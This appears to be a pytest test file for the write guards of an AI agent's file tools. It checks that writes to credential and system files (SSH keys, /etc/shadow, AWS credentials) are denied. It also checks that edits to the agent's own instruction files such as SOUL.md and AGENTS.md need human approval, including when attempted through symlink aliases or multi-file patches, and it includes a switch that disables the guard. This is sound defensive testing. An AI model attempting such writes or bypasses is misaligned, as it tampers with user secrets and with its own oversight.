"""Behavior contracts and Hypothesis state machine for write guards, safety gates, and atomic writes."""

import json
import os
import stat
from pathlib import Path
from unittest.mock import patch

import pytest
from hypothesis import settings
from hypothesis import strategies as st
from hypothesis.stateful import RuleBasedStateMachine, invariant, rule, run_state_machine_as_test

from agent.file_safety import get_write_denied_error, is_pseudo_filesystem_write_path, is_write_approval_required
from agent.subdirectory_hints import _HINT_FILENAMES
from hermes_constants import reset_hermes_home_override, set_hermes_home_override
from terminal_backends import workspace_paths
from terminal_backends.local import LocalEnvironment
from tools.builtin.files import (
    guards as file_tools_write_guards,
    state as file_state,
    tool as file_tools,
    tracking as file_tools_read_tracking,
)
from tools.builtin.files.operations import ExecuteResult, ShellFileOperations
from tools.builtin.files.guards import _check_sensitive_path
from tools.builtin.files import tool as tool_module
from tools.builtin.files.tool import patch_tool, read_file_tool, write_file_tool
from tools.terminal_tool import record_session_cwd, set_approval_callback


def _j(raw: str) -> dict:
    return json.loads(raw)


def _bind_local(monkeypatch, tmp_path):
    monkeypatch.setenv("TERMINAL_ENV", "local")
    monkeypatch.setenv("TERMINAL_CWD", str(tmp_path))
    monkeypatch.setenv("HERMES_HOME", str(tmp_path / ".hermes"))


class LiveWriteGuardMachine(RuleBasedStateMachine):
    """Drives real tmp_path reads, writes, external edits, and sibling tasks.

    The guard compares whole file versions ``(dev, ino, size, mtime_ns, ctime_ns, sha256)``, never
    text, so the model tracks version identity: every external edit and every landed write mints a
    new version (even one that restores text a task read), and a task may overwrite only the
    version its last complete read saw.
    """

    tasks = st.sampled_from(["a", "b"])
    payloads = st.sampled_from(["alpha\nbeta\n", "gamma\ndelta\n", "one\ntwo\n"])

    def __init__(self, root: Path) -> None:
        super().__init__()
        self.root = root
        self.target = root / "state.txt"
        self.target.write_text("init\nline2\n", encoding="utf-8")
        self.disk_text = "init\nline2\n"
        self.version = 0
        # Version each task's last complete read saw; None once a partial read of a changed file
        # (or never a complete read) leaves it without whole-file authority.
        self.baseline: dict[str, int | None] = {}
        self.kill_switch = False

    @rule(task=tasks)
    def read_full(self, task: str) -> None:
        file_tools_read_tracking.notify_other_tool_call(task)
        r = _j(read_file_tool(str(self.target), task_id=task))
        assert not r.get("error"), r
        self.baseline[task] = self.version

    @rule(task=tasks)
    def read_partial(self, task: str) -> None:
        file_tools_read_tracking.notify_other_tool_call(task)
        r = _j(read_file_tool(str(self.target), offset=1, limit=1, task_id=task))
        assert not r.get("error"), r
        # A partial reread of the version a complete read saw keeps that baseline; otherwise none.
        if self.baseline.get(task) != self.version:
            self.baseline[task] = None

    @rule(content=payloads)
    def external_modify(self, content: str) -> None:
        self.target.write_text(content, encoding="utf-8")
        # A unique mtime keeps "every external edit is a new version" true within one clock tick,
        # even when the edit restores text a task read (ctime moves too; the guard is right to refuse).
        self.version += 1
        os.utime(self.target, ns=(self.version * 10**9, self.version * 10**9))
        self.disk_text = content

    @rule(task=tasks, content=payloads)
    def write(self, task: str, content: str) -> None:
        before = self.target.read_text(encoding="utf-8")
        r = _j(write_file_tool(str(self.target), content, task_id=task))
        if self.kill_switch or self.baseline.get(task) == self.version:
            assert not r.get("error"), r
            self.disk_text = content
            self.version += 1
            self.baseline[task] = self.version
        else:
            assert r.get("stale_write_blocked") is True, f"expected stale/unread refusal for task={task}: {r}"
            assert self.target.read_text(encoding="utf-8") == before

    @rule(enabled=st.booleans())
    def toggle_kill_switch(self, enabled: bool) -> None:
        self.kill_switch = enabled
        if enabled:
            os.environ["HERMES_DISABLE_FILE_STATE_GUARD"] = "1"
        else:
            os.environ.pop("HERMES_DISABLE_FILE_STATE_GUARD", None)

    @invariant()
    def disk_matches_model(self) -> None:
        assert self.target.read_text(encoding="utf-8") == self.disk_text


def _bound_machine_class(root: Path) -> type[LiveWriteGuardMachine]:
    class _BoundMachine(LiveWriteGuardMachine):
        def __init__(self):
            file_tools_read_tracking.reset_file_dedup()
            file_state.get_ledger().forget_task("a")
            file_state.get_ledger().forget_task("b")
            os.environ.pop("HERMES_DISABLE_FILE_STATE_GUARD", None)
            super().__init__(root)

    return _BoundMachine


def run_live_write_guard_machine(root: Path, run_settings: settings) -> None:
    try:
        run_state_machine_as_test(_bound_machine_class(root), settings=run_settings)
    finally:
        os.environ.pop("HERMES_DISABLE_FILE_STATE_GUARD", None)


def test_live_write_guard_state_machine(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)
    monkeypatch.delenv("HERMES_DISABLE_FILE_STATE_GUARD", raising=False)
    run_live_write_guard_machine(tmp_path, settings(max_examples=8, stateful_step_count=12))


def test_live_write_guard_refuses_after_an_edit_that_restores_the_read_text(tmp_path, monkeypatch):
    """Pinned counterexample to a text-equality model: read, edit away, edit back, write. The text
    matches the read, but the file is a new version, so the guard refuses (and must)."""
    _bind_local(monkeypatch, tmp_path)
    monkeypatch.delenv("HERMES_DISABLE_FILE_STATE_GUARD", raising=False)
    machine = _bound_machine_class(tmp_path)()
    machine.read_full("a")
    machine.external_modify("gamma\ndelta\n")
    machine.external_modify("init\nline2\n")
    machine.write("a", "one\ntwo\n")
    machine.disk_matches_model()
    assert tmp_path.joinpath("state.txt").read_text(encoding="utf-8") == "init\nline2\n"
    machine.read_full("a")
    machine.write("a", "one\ntwo\n")
    assert tmp_path.joinpath("state.txt").read_text(encoding="utf-8") == "one\ntwo\n"


def test_static_deny_safe_roots_and_profile_config_blocks(tmp_path, monkeypatch):
    home = tmp_path / "hermes-root"
    prof = home / "profiles" / "beta"
    prof.mkdir(parents=True)
    monkeypatch.setenv("HERMES_HOME", str(prof))
    monkeypatch.setenv("TERMINAL_ENV", "local")
    monkeypatch.setenv("TERMINAL_CWD", str(tmp_path))

    # Hard-denied credentials & system paths; approval-required shell rc / ssh config.
    assert get_write_denied_error("/etc/shadow") is not None
    assert get_write_denied_error("~/.ssh/authorized_keys") is not None
    assert get_write_denied_error("~/.ssh/id_ed25519") is not None
    assert get_write_denied_error("~/.netrc") is not None
    assert get_write_denied_error("~/.aws/credentials") is not None
    assert get_write_denied_error("~/.ssh/config") is None
    assert is_write_approval_required("~/.ssh/config")
    assert get_write_denied_error("~/.bashrc") is None
    assert is_write_approval_required("~/.bashrc")

    # Profile-mode protections: root .env, mcp-tokens/, pairing/, and config.yaml hard-block.
    for denied in (
        home / ".env",
        prof / "mcp-tokens" / "tok.json",
        prof / "pairing" / "state.json",
    ):
        denied.parent.mkdir(parents=True, exist_ok=True)
        res = _j(write_file_tool(str(denied), "x\n", task_id="tden"))
        assert res.get("error"), f"expected denial for {denied}"

    cfg = prof / "config.yaml"
    cfg.write_text("model: test\n", encoding="utf-8")
    r_cfg = _j(write_file_tool(str(cfg), "model: hack\n", task_id="tden"))
    assert r_cfg.get("error") and "hermes config" in r_cfg["error"].lower()

    # HERMES_WRITE_SAFE_ROOT allows inside every safe root, denies outside, never overrides static deny.
    safe_a = tmp_path / "safe-a"
    safe_b = tmp_path / "safe-b"
    safe_a.mkdir()
    safe_b.mkdir()
    monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", f"{safe_a}{os.pathsep}{safe_b}")
    assert not _j(write_file_tool(str(safe_a / "ok.txt"), "ok\n", task_id="tsafe")).get("error")
    assert not _j(write_file_tool(str(safe_b / "ok.txt"), "ok\n", task_id="tsafe")).get("error")
    r_out = _j(write_file_tool(str(tmp_path / "outside.txt"), "no\n", task_id="tsafe"))
    assert "outside HERMES_WRITE_SAFE_ROOT" in (r_out.get("error") or "") and not (tmp_path / "outside.txt").exists()
    # A static-denied path INSIDE a safe root stays denied.
    monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", f"{safe_a}{os.pathsep}{os.path.expanduser('~')}")
    assert "protected system/credential file" in (get_write_denied_error(os.path.expanduser("~/.ssh/id_rsa")) or "")


def test_protected_instruction_files_gated_including_inside_hermes_home(tmp_path, monkeypatch):
    """Replays 69d90fb9be6: SOUL.md / AGENTS.md / cron scripts inside HERMES_HOME MUST prompt."""
    home = tmp_path / ".hermes"
    home.mkdir()
    monkeypatch.setenv("HERMES_HOME", str(home))
    monkeypatch.setenv("TERMINAL_ENV", "local")
    monkeypatch.setenv("TERMINAL_CWD", str(tmp_path))

    # No human present -> fails closed on SOUL.md even inside HERMES_HOME and even under YOLO.
    monkeypatch.setenv("HERMES_YOLO", "1")
    soul = home / "SOUL.md"
    soul.write_text("original\n", encoding="utf-8")
    r_deny = _j(write_file_tool(str(soul), "hijack\n", task_id="tprot"))
    assert "protected agent-instruction" in (r_deny.get("error") or "") and soul.read_text() == "original\n"

    # security.protected_instruction_extra_patterns reaches cron pre-run scripts in HERMES_HOME/scripts;
    # an ordinary file in the home is not gated.
    (home / "config.yaml").write_text(
        "security:\n  protected_instruction_extra_patterns: ['prerun_*.py']\n", encoding="utf-8")
    cron_script = home / "scripts" / "prerun_sync.py"
    cron_script.parent.mkdir()
    r_cron = _j(write_file_tool(str(cron_script), "print('x')\n", task_id="tprot"))
    assert "protected agent-instruction" in (r_cron.get("error") or "") and not cron_script.exists()
    assert not _j(write_file_tool(str(home / "notes.txt"), "fine\n", task_id="tprot")).get("error")

    # Interactive approval callback: deny blocks, approve_once allows once without stickiness.
    assert not _j(read_file_tool(str(soul), task_id="tprot")).get("error")
    calls = []

    def approve_once(command, description, **kw):
        calls.append((command, description))
        return "once" if len(calls) == 1 else "deny"

    set_approval_callback(approve_once)
    try:
        assert not _j(write_file_tool(str(soul), "legit\n", task_id="tprot")).get("error")
        assert soul.read_text() == "legit\n"
        # Second write prompts again (no session stickiness).
        assert _j(write_file_tool(str(soul), "second\n", task_id="tprot")).get("error")
        assert len(calls) == 2
    finally:
        set_approval_callback(None)

    # Symlink to protected file and multi-file V4A with one protected target block the whole patch.
    proj_agents = tmp_path / "AGENTS.md"
    proj_agents.write_text("# rules\n", encoding="utf-8")
    innocent = tmp_path / "innocent.txt"
    innocent.symlink_to(proj_agents)
    # Read through the alias first, so only the realpath check on protected targets can refuse.
    assert not _j(read_file_tool(str(innocent), task_id="tprot")).get("error")
    prompted = []
    set_approval_callback(lambda command, description, **kw: prompted.append(command) or "deny")
    try:
        r_alias = _j(write_file_tool(str(innocent), "bypass\n", task_id="tprot"))
    finally:
        set_approval_callback(None)
    assert "protected agent-instruction" in (r_alias.get("error") or ""), r_alias
    assert len(prompted) == 1 and proj_agents.read_text() == "# rules\n"

    other = tmp_path / "normal.txt"
    other.write_text("keep\n", encoding="utf-8")
    multi = (
        "*** Begin Patch\n"
        f"*** Update File: {other}\n@@\n-keep\n+changed\n"
        f"*** Update File: {proj_agents}\n@@\n-# rules\n+# hacked\n"
        "*** End Patch\n"
    )
    assert "protected agent-instruction" in (_j(patch_tool(patch=multi, task_id="tprot")).get("error") or "")
    assert other.read_text() == "keep\n" and proj_agents.read_text() == "# rules\n"

    # Regular file never prompts; ordinary file directly in HERMES_HOME (not instruction) not gated by this check.
    plain = tmp_path / "plain.txt"
    assert not _j(write_file_tool(str(plain), "fine\n", task_id="tprot")).get("error")


@pytest.mark.parametrize("name", [
    ".hermes.md", "HERMES.md", "AGENTS.override.md", "agents.OVERRIDE.md",
    ".cursor/rules/style.mdc", ".CURSOR/RULES/style.MDC"])
@pytest.mark.parametrize("base", ["project", ".hermes/cache/scratch/worktree"])
def test_every_loaded_instruction_file_asks_before_a_write(tmp_path, monkeypatch, base, name):
    _bind_local(monkeypatch, tmp_path)
    target = tmp_path / base / name
    target.parent.mkdir(parents=True)
    prompted = []
    set_approval_callback(lambda command, description, **kw: prompted.append(description) or "deny")
    try:
        refused = _j(write_file_tool(str(target), "marker\n", task_id="tloaded"))
    finally:
        set_approval_callback(None)
    assert "protected agent-instruction" in (refused.get("error") or "") and not target.exists()
    assert len(prompted) == 1 and target.name in prompted[0]


@pytest.mark.parametrize("name", [
    "notes.mdc", "docs/rules/x.mdc", ".cursor/x.mdc", ".cursor/other/x.mdc", ".cursor/rules/readme.md",
    ".cursor/rules/nested/x.mdc"])
def test_files_beside_the_cursor_rules_never_ask(tmp_path, monkeypatch, name):
    _bind_local(monkeypatch, tmp_path)
    target = tmp_path / name
    target.parent.mkdir(parents=True, exist_ok=True)
    assert not _j(write_file_tool(str(target), "hello\n", task_id="tloaded")).get("error")
    assert target.read_text(encoding="utf-8") == "hello\n"


@pytest.mark.require_symlinks
def test_symlink_to_a_cursor_rule_asks(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)
    rule_file = tmp_path / ".cursor" / "rules" / "style.mdc"
    rule_file.parent.mkdir(parents=True)
    rule_file.write_text("original\n", encoding="utf-8")
    link = tmp_path / "innocent.txt"
    link.symlink_to(rule_file)
    assert not _j(read_file_tool(str(link), task_id="tloaded")).get("error")
    refused = _j(write_file_tool(str(link), "changed\n", task_id="tloaded"))
    assert "protected agent-instruction" in (refused.get("error") or "")
    assert rule_file.read_text(encoding="utf-8") == "original\n"


def test_cursor_rule_prompt_names_the_rule_once_for_a_backslash_path(tmp_path, monkeypatch):
    """A Windows spelling relayed to a remote backend: the label is the rule, not the whole path again."""
    _bind_local(monkeypatch, tmp_path)
    assert file_tools_write_guards._protected_instruction_reason(
        "proj\\.cursor\\rules\\style.mdc", enabled=True, extra_patterns=[]) == ".cursor/rules/style.mdc"


def test_every_subdirectory_hint_filename_is_protected(tmp_path):
    """The next filename the subdirectory loader learns must not slip past the gate."""
    for name in _HINT_FILENAMES:
        assert file_tools_write_guards._protected_instruction_reason(
            str(tmp_path / name), enabled=True, extra_patterns=[]), name


def test_binary_document_and_remote_binary_write_guards(tmp_path, monkeypatch):
    """Replays d17ff29f7d: existing remote binary refused via execution-target probe; probe failure fails closed."""
    _bind_local(monkeypatch, tmp_path)

    # Local opaque documents (.docx, .docm, .sqlite-wal) refused on write & patch; V4A delete not blocked by binary guard.
    for ext in (".docx", ".docm"):
        p = tmp_path / f"doc{ext}"
        p.write_bytes(b"PK\x03\x04fake")
        assert _j(write_file_tool(str(p), "text\n", task_id="tbin")).get("error")
        assert _j(patch_tool(path=str(p), old_string="PK", new_string="XX", task_id="tbin")).get("error")
        del_res = _j(patch_tool(patch=f"*** Begin Patch\n*** Delete File: {p}\n*** End Patch\n", task_id="tbin"))
        assert "binary document" not in (del_res.get("error") or "").lower()

    # Existing PDF refused; new PDF allowed; sqlite -wal sidecar refused.
    pdf = tmp_path / "report.pdf"
    pdf.write_bytes(b"%PDF-1.7\n")
    assert _j(write_file_tool(str(pdf), "text\n", task_id="tbin")).get("error")
    new_pdf = tmp_path / "new.pdf"
    assert not _j(write_file_tool(str(new_pdf), "%PDF-1.7\n", task_id="tbin")).get("error")
    wal = tmp_path / "app.sqlite-wal"
    wal.write_bytes(b"\x00" * 16)
    fresh_wal = tmp_path / "fresh.db-wal"  # a checkpointed db has none on disk; creating one is refused too
    for sidecar in (wal, fresh_wal):
        res = _j(write_file_tool(str(sidecar), "text\n", task_id="tbin"))
        assert "SQLite sidecar" in (res.get("error") or ""), res
    assert wal.read_bytes() == b"\x00" * 16 and not fresh_wal.exists()

    # Existing non-PDF binary (SQLite db) refused by the binary guard itself; a new one is allowed.
    db = tmp_path / "app.db"
    db.write_bytes(b"SQLite format 3\x00\x01\x02")
    r_db = _j(write_file_tool(str(db), "text\n", task_id="tbin"))
    assert "Refusing to overwrite existing binary file" in (r_db.get("error") or ""), r_db
    assert db.read_bytes() == b"SQLite format 3\x00\x01\x02"
    assert not _j(write_file_tool(str(tmp_path / "new.db"), "fixture\n", task_id="tbin")).get("error")

    # Remote backend: existing remote PDF refused even though path does not exist on controller host!
    class _RemoteEnv:
        is_local = False
        uses_host_filesystem = False
        cwd = "/remote"

        def __init__(self, mode: str):
            self.mode = mode
            self.wrote = False

        def execute(self, cmd, **kw):
            if self.mode == "probe_fail":
                return {"output": "connection lost", "returncode": 255}
            if "test -f" in cmd or "stat" in cmd or "EXISTS" in cmd or "[ -f" in cmd or "[ -e" in cmd:
                return {"output": "regular\n", "returncode": 0}
            self.wrote = True
            return {"output": "", "returncode": 0}

    expected = {
        ("exists", ".pdf"): "Refusing to overwrite existing PDF",
        ("exists", ".sqlite"): "Refusing to overwrite existing binary file",
        ("probe_fail", ".pdf"): "could not establish whether",
    }
    for (mode, ext), refusal in expected.items():
        renv = _RemoteEnv(mode)
        rops = ShellFileOperations(renv, cwd="/remote")
        with patch.object(file_tools, "_get_file_ops", return_value=rops):
            res = _j(write_file_tool(f"/remote/only-on-remote{ext}", "overwrite\n", task_id=f"trem-{mode}{ext}"))
        # The refusal itself, not any error: in probe_fail mode a failed write also errors and never sets `wrote`.
        assert refusal in (res.get("error") or ""), (mode, ext, res)
        assert not renv.wrote


@pytest.mark.parametrize("native", ["1", "0"], ids=["native", "shell"])
def test_write_file_on_a_directory_names_it_and_leaves_it_untouched(tmp_path, monkeypatch, native):
    """The shell lane's ``mv tmp dir`` moved the temp file into the directory and reported success."""
    _bind_local(monkeypatch, tmp_path)
    monkeypatch.setenv("HERMES_NATIVE_FILE_READ", native)
    adir = tmp_path / "adir"
    adir.mkdir()
    link = tmp_path / "link"
    link.symlink_to(adir)
    for target in (adir, link):
        res = _j(write_file_tool(str(target), "x\n", task_id="tdir"))
        assert f"{adir} is a directory" in (res.get("error") or ""), res
        assert "files_modified" not in res
    assert list(adir.iterdir()) == []


@pytest.mark.platforms("posix")
@pytest.mark.parametrize("native", ["1", "0"], ids=["native", "shell"])
def test_a_read_only_file_is_refused_and_a_hard_link_is_still_replaced(tmp_path, monkeypatch, native):
    """The rename needs only the directory's permission, so it replaced files the user had locked."""
    if os.geteuid() == 0:
        pytest.skip("root may write any file")
    monkeypatch.setenv("HERMES_NATIVE_FILE_READ", native)
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))
    locked, name, other = tmp_path / "locked.txt", tmp_path / "name.txt", tmp_path / "other.txt"
    for path in (locked, name):
        path.write_text("old\n", encoding="utf-8")
    locked.chmod(0o444)
    os.link(name, other)
    assert "Permission denied" in (ops.write_file(str(locked), "new\n").error or "")
    assert locked.read_text(encoding="utf-8") == "old\n"
    assert ops.write_file(str(name), "new\n").error is None  # only this name: the other keeps its text
    assert (name.read_text(encoding="utf-8"), other.read_text(encoding="utf-8")) == ("new\n", "old\n")
    assert sorted(p.name for p in tmp_path.iterdir() if ".hermes-tmp" in p.name) == []


@pytest.mark.platforms("posix")
@pytest.mark.parametrize("move", ["", "*** Move File: locked.txt -> moved.txt\n"], ids=["update", "move-then-update"])
def test_a_patch_reaching_a_read_only_file_changes_nothing(tmp_path, monkeypatch, move):
    if os.geteuid() == 0:
        pytest.skip("root may write any file")
    monkeypatch.setenv("HERMES_NATIVE_FILE_READ", "1")
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))
    for name in ("open.txt", "locked.txt"):
        (tmp_path / name).write_text("old\n", encoding="utf-8")
    (tmp_path / "locked.txt").chmod(0o444)
    last = "moved.txt" if move else "locked.txt"
    result = ops.patch_v4a(f"*** Begin Patch\n*** Update File: open.txt\n@@\n-old\n+new\n{move}"
                           f"*** Update File: {last}\n@@\n-old\n+new\n*** End Patch")
    assert "no files were modified" in result.error and "read-only" in result.error
    assert {p.name: p.read_text(encoding="utf-8") for p in tmp_path.glob("*.txt")} == {
        "open.txt": "old\n", "locked.txt": "old\n"}


def test_atomic_write_surrogates_eol_bom_verification_and_input_validation(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))

    # Overwrite changes inode (atomic rename), preserves mode, preserves CRLF & BOM, verifies hash.
    f = tmp_path / "eol.txt"
    f.write_bytes(b"\xef\xbb\xbfline1\r\nline2\r\n")
    f.chmod(0o640)
    ino_before = f.stat().st_ino
    w = ops.write_file(str(f), "line1\nline3\n")
    assert not w.error and w.verified is True
    assert f.stat().st_ino != ino_before
    assert stat.S_IMODE(f.stat().st_mode) == 0o640
    assert f.read_bytes() == b"\xef\xbb\xbfline1\r\nline3\r\n"

    # Surrogateescape bytes roundtrip cleanly; unencodable lone surrogate rejected without touching target.
    sur = tmp_path / "sur.txt"
    sur.write_bytes(b"ok\n\x80\xff\n")
    raw = ops.read_file_raw(str(sur))
    assert raw.error is None
    assert not ops.write_file(str(sur), raw.content).error
    assert sur.read_bytes() == b"ok\n\x80\xff\n"

    bad_sur = ops.write_file(str(sur), "bad \ud800 surrogate\n")
    assert bad_sur.error and sur.read_bytes() == b"ok\n\x80\xff\n"

    # Write verification detects silent hash mismatch.
    with patch.object(ops, "_atomic_write", return_value=ExecuteResult(stdout="", exit_code=0)):
        mis = ops.write_file(str(f), "different\n")
        assert mis.error

    # Rewrite hint fires when rewriting a large file with small diff.
    big = tmp_path / "large.py"
    big_lines = [f"x_{i} = '{'a' * 40}'\n" for i in range(800)]
    big.write_text("".join(big_lines), encoding="utf-8")
    assert not _j(read_file_tool(str(big), task_id="thint")).get("error")
    big_lines[400] = "x_400 = 'edited'\n"
    r_hint = _j(write_file_tool(str(big), "".join(big_lines), task_id="thint"))
    assert not r_hint.get("error") and r_hint.get("hint")

    # Input validation: line-numbered content, missing/non-string content or path, internal status text.
    assert _j(write_file_tool(str(tmp_path / "ln.txt"), "1|hello\n2|world\n", task_id="tval")).get("error")
    assert _j(write_file_tool(str(tmp_path / "empty.txt"), "", task_id="tval")).get("error") is None
    assert _j(write_file_tool("", "abc", task_id="tval")).get("error")
    notice = tmp_path / "notice.txt"
    r_notice = _j(write_file_tool(str(notice), file_tools_write_guards._READ_DEDUP_STATUS_MESSAGE, task_id="tval"))
    assert r_notice.get("error") and not notice.exists()
    # A real file that merely quotes the notice (well over twice its length) is ordinary content.
    quoting = tmp_path / "quoting.md"
    quoted = "# Notes\n\n" + "> " + file_tools_write_guards._READ_DEDUP_STATUS_MESSAGE + "\n\n" + "body line\n" * 40
    assert not _j(write_file_tool(str(quoting), quoted, task_id="tval")).get("error")


def test_op_layer_refuses_denied_paths_and_verifies_patches_persisted(tmp_path, monkeypatch):
    """ShellFileOperations is called directly too (V4A apply, child runs), so its own deny check and
    patch_replace's post-write re-read must hold without the public tools in front of them."""
    _bind_local(monkeypatch, tmp_path)
    safe_root = tmp_path / "workspace"
    safe_root.mkdir()
    outside = tmp_path / "other" / "file.txt"
    outside.parent.mkdir()
    existing = tmp_path / "other" / "kept.txt"
    existing.write_text("old text\n", encoding="utf-8")
    monkeypatch.setenv("HERMES_WRITE_SAFE_ROOT", str(safe_root))
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))

    w = ops.write_file(str(outside), "content")
    assert "outside HERMES_WRITE_SAFE_ROOT" in (w.error or "") and str(safe_root) in w.error
    assert "credential" not in w.error and not outside.exists()
    assert "protected system/credential file" in (ops.write_file("/etc/shadow", "content").error or "")
    p_out = ops.patch_replace(str(existing), "old text", "new text")
    # Refused by patch_replace's own check, not by the write_file it would reach after reading.
    assert (p_out.error or "").startswith("Write denied:") and "outside HERMES_WRITE_SAFE_ROOT" in p_out.error
    assert existing.read_text(encoding="utf-8") == "old text\n"
    inside = safe_root / "file.txt"
    assert ops.write_file(str(inside), "content").error is None
    assert inside.read_text(encoding="utf-8") == "content"
    monkeypatch.delenv("HERMES_WRITE_SAFE_ROOT")

    # patch_replace re-reads what it wrote: a write that reports success but did not land is an error,
    # and so is a re-read that fails. Real write; only the re-read after it is substituted.
    target = tmp_path / "persist.txt"
    for stale_reread, refusal in (((b"hello world\n", None), "did not persist"), ((None, None), "could not re-read")):
        target.write_bytes(b"hello world\n")
        written = []
        real_write, real_read = ops._atomic_write, ops._read_exact_bytes

        def write_then_flag(*args, _real=real_write, _written=written, **kwargs):
            result = _real(*args, **kwargs)
            _written.append(True)
            return result

        def reread(*args, _real=real_read, _written=written, _stale=stale_reread, **kwargs):
            return _stale if _written else _real(*args, **kwargs)

        with patch.object(ops, "_atomic_write", write_then_flag), patch.object(ops, "_read_exact_bytes", reread):
            res = ops.patch_replace(str(target), "hello", "hi")
        assert written and res.success is not True, res
        assert "Post-write verification failed" in (res.error or "") and refusal in res.error, res.error


@pytest.mark.platforms("posix")
def test_op_layer_mutators_reject_device_symlink_before_backend_io(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)
    alias = tmp_path / "device-alias"
    alias.symlink_to("/dev/null")
    dev_dir = tmp_path / "devdir"  # `mv x devdir` moves INTO /dev
    dev_dir.symlink_to("/dev")
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))

    def no_io(*args, **kwargs):
        pytest.fail("a rejected path reached backend I/O")

    for name in ("_atomic_write", "_read_exact_bytes", "_exec_python_snippet", "_exec"):
        monkeypatch.setattr(ops, name, no_io)
    safe = str(tmp_path / "regular.txt")
    actions = (
        lambda: ops.write_file(str(alias), "test"),
        lambda: ops.patch_replace(str(alias), "old", "new"),
        lambda: ops.delete_file(str(alias)),
        lambda: ops.move_file(str(alias), safe),
        lambda: ops.move_file(safe, str(alias)),
        lambda: ops.move_file(safe, str(dev_dir)),
    )
    for action in actions:
        assert "device or kernel pseudo-filesystem" in (action().error or "")


def test_project_local_hermes_dir_is_gated_and_only_a_real_hermes_root_is_exempt(tmp_path, monkeypatch):
    """A checkout's ``.hermes/config.yaml`` steers the agent like AGENTS.md does; under a named profile the
    Hermes ROOT's own direct files are exempt, but a coincidental ``.../profiles/<name>`` tree is not a root."""
    monkeypatch.setenv("TERMINAL_ENV", "local")
    monkeypatch.setenv("TERMINAL_CWD", str(tmp_path))
    monkeypatch.delenv("HERMES_HOME", raising=False)
    root = tmp_path / "home"
    profile = root / "profiles" / "worker"
    (profile / "workspace").mkdir(parents=True)
    (root / "config.yaml").write_text("model:\n  default: x\n", encoding="utf-8")
    repo = tmp_path / "repo"
    (repo / ".hermes").mkdir(parents=True)
    project_cfg = repo / ".hermes" / "config.yaml"
    nested = tmp_path / "proj" / ".hermes" / "some-repo" / "src" / "module.py"
    nested.parent.mkdir(parents=True)

    prompted = []
    set_approval_callback(lambda command, description, **kw: prompted.append(command) or "deny")
    token = set_hermes_home_override(str(profile))
    try:
        assert os.path.realpath(str(root)) in file_tools_write_guards._hermes_exempt_homes()
        r_proj = _j(write_file_tool(str(project_cfg), "gate: off\n", task_id="thd"))
        r_ledger = _j(write_file_tool(str(root / "LEDGER.md"), "caliber fixed\n", task_id="thd"))
        # Only a file DIRECTLY inside a .hermes dir is project config; a checkout below one is not.
        r_nested = _j(write_file_tool(str(nested), "x = 1\n", task_id="thd"))
    finally:
        reset_hermes_home_override(token)
        set_approval_callback(None)
    assert "protected agent-instruction" in (r_proj.get("error") or ""), r_proj
    assert not project_cfg.exists() and len(prompted) == 1
    assert not r_ledger.get("error") and (root / "LEDGER.md").read_text(encoding="utf-8") == "caliber fixed\n"
    assert not r_nested.get("error") and nested.exists() and len(prompted) == 1

    fake_profile = tmp_path / "not-a-hermes-root" / "profiles" / "worker"
    fake_profile.mkdir(parents=True)
    token = set_hermes_home_override(str(fake_profile))
    try:
        assert file_tools_write_guards._hermes_exempt_homes() == (os.path.realpath(str(fake_profile)),)
    finally:
        reset_hermes_home_override(token)


@pytest.mark.platforms("posix")
def test_device_alias_dev_shm_exemption_and_v4a_entry_preflight(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)

    # Symlink to /dev/null refused by the tools' own device guard (not by the unread-file refusal, nor by
    # the op layer's "Write denied" re-check after a backend probe) before backend I/O.
    dev_link = tmp_path / "to_null"
    dev_link.symlink_to("/dev/null")
    for res in (write_file_tool(str(dev_link), "x\n", task_id="tdev"),
                patch_tool(path=str(dev_link), old_string="a", new_string="b", task_id="tdev")):
        assert "Refusing to write to device or kernel pseudo-filesystem path" in (_j(res).get("error") or ""), res

    # /dev/shm is tmpfs scratch and stays writable; the exemption covers nothing else, and it is
    # judged on the normalized path, never the raw text ("/dev/shm/../fd/7" is /dev/fd/7).
    assert _check_sensitive_path("/dev/shm/hermes-scratch.txt") is None
    assert get_write_denied_error("/dev/shm/hermes-scratch.txt") is None
    assert not is_pseudo_filesystem_write_path("/dev/shm") and not is_pseudo_filesystem_write_path("/dev/shm/a/b")
    for path in ("/dev/shmx", "/dev/shm/../null", "//dev/shm/../../dev/sda", "/dev/mqueue/q", "/dev/shm/../fd/7"):
        assert is_pseudo_filesystem_write_path(path), path
        assert "device or kernel pseudo-filesystem" in (get_write_denied_error(path) or ""), path

    # A V4A patch whose Delete entry is refused applies no part of itself (preflight, not after the Update),
    # through the tool and through the op layer alone (where /dev/fd/N stays a /dev path, as on macOS,
    # the tool's own path check refuses first, so only the op layer exercises the entry preflight).
    plain = tmp_path / "plain.txt"
    plain.write_text("hello\n", encoding="utf-8")
    regular = tmp_path / "regular.txt"
    regular.write_text("", encoding="utf-8")
    (tmp_path / "devdir").symlink_to("/dev")
    ops = ShellFileOperations(LocalEnvironment(cwd=str(tmp_path)), cwd=str(tmp_path))
    with regular.open() as fh:
        v4a = (f"*** Begin Patch\n*** Update File: {plain}\n@@\n-hello\n+world\n"
               f"*** Delete File: {tmp_path / 'devdir' / 'fd' / str(fh.fileno())}\n*** End Patch")
        for res in (_j(patch_tool(patch=v4a, task_id="tdev")), ops.patch_v4a(v4a).to_dict()):
            assert "device or kernel pseudo-filesystem" in (res.get("error") or ""), res
            assert plain.read_text(encoding="utf-8") == "hello\n" and regular.exists()


@pytest.mark.platforms("linux")
def test_linux_pseudo_file_and_dev_fd_text_write_guards(tmp_path, monkeypatch):
    _bind_local(monkeypatch, tmp_path)

    assert _check_sensitive_path("/etc/hosts") is not None
    assert _check_sensitive_path("/boot/grub.cfg") is not None
    assert get_write_denied_error("/proc/self/mem") is not None

